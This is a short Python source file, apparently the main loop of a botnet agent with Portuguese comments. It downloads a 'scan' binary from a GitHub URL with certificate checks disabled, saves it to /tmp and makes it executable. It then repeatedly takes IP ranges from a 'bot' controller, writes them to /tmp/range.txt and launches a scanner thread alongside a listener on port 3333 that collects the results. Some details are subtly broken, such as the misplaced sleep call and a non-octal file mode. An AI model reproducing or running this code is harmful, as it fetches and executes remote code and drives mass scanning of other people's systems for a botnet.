import requests
import os , subprocess , time, threading , urllib3

from recv import  agent_bind
from bot import bot
from scan import execute_scan
from proc import proc




urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)    #disable avisos 
 

url_scan='https://github.com/atilaadmin/atila/raw/refs/heads/master/scan/scan'


def get_range():

 try:
 
  print('abaixando scann ..... ')
  scan_byte = requests.get(url_scan, timeout=10, verify=False)
  sb = open('/tmp/scan', 'wb')
  sb.write(scan_byte.content)
  sb.close()  #close fd
  os.chmod('/tmp/scan', 777)
  print('pegando a url onde eu vo abaixa os range de ips para o scan consumir')
  while(1):

    url_cidr =  bot()  #url and range exclusivo do bot que ta pegando na hora
    if '/'   in url_cidr:

     print('recv by ip/cidr not url')
     r = open('/tmp/range.txt', 'w')  #save range ip in range.txt 
     r.write(url_cidr + '\n')
     r.close()
  
     t1 = threading.Thread(target=execute_scan)
     t2 = threading.Thread(target=agent_bind)  #listen in port 3333  to recv ip  send by scan
     t1.start()
     t2.start()
     continue
     


  time.sleep(5)  #sleep to next round

 except Exception as e:
   print(e)

